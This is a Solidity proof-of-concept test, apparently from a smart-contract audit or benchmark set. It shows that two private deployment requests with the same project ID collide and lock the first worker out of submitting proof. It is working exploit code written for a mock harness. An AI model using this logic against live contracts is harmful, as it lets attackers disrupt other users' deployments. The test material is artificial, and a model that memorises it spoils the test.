// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L03_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER1 = address(0x1111);
    address internal constant WORKER2 = address(0x2222);

    string internal constant PROPOSAL = "base64Proposal";
    string internal constant URL1 = "https://one.example";
    string internal constant URL2 = "https://two.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _victim(USER);
        _attacker(address(this));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(USER);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, PROPOSAL, WORKER1, URL1);

        bool secondOk;
        vm.prank(USER);
        try blueprint.createProjectIDAndPrivateDeploymentRequest(pid, PROPOSAL, WORKER2, URL2) returns (bytes32 req2) {
            secondOk = true;
            assertEq(req2, req1, "request IDs did not collide");

            bool proofOk;
            vm.prank(WORKER1);
            try blueprint.submitProofOfDeployment(pid, req1, "proof") {
                proofOk = true;
            } catch {
                proofOk = false;
            }
            assertFalse(proofOk, "first worker still able to submit proof");
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "second private deployment request reverted; no collision");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);

        mockToken.mint(USER, 10e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
